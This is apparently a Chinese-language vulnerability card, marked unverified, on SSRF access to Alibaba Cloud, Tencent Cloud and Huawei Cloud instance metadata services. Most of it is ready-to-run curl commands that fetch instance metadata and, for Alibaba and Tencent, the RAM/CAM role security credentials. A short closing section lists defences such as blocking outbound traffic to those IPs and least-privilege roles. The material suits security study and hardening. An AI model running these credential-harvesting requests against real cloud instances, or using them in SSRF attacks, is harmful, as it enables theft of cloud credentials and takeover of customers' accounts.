---
title: [云] 阿里云 / 腾讯云 metadata 未授权
cve: -
severity: high
cvss: 8.6
product: 阿里云 ECS / 腾讯云 CVM
verified: false
sources: 公开资料整理（厂商公告 / 公开分析）
---

## 一句话
国内云厂商的 metadata 服务同样可被 SSRF 打到，能拿实例角色凭据。

## 阿里云
```bash
# 需要加 Metadata 头，或走 100.100.100.200
curl -s -H "Metadata: true" http://100.100.100.200/latest/meta-data/
curl -s -H "Metadata: true" http://100.100.100.200/latest/meta-data/ram/security-credentials/
curl -s -H "Metadata: true" http://100.100.100.200/latest/meta-data/ram/security-credentials/<role>
```

## 腾讯云
```bash
curl -s http://metadata.tencentyun.com/latest/meta-data/
curl -s http://metadata.tencentyun.com/latest/meta-data/cam/security-credentials/
curl -s http://metadata.tencentyun.com/latest/meta-data/cam/security-credentials/<role>
```

## 华为云
```bash
curl -s http://169.254.169.254/openstack/latest/meta_data.json
```

## 修复
```
应用侧禁止出站到这些 IP
实例角色最小权限
开云厂商的 SSRF 防护（阿里云的 metadata 强制 token）
```
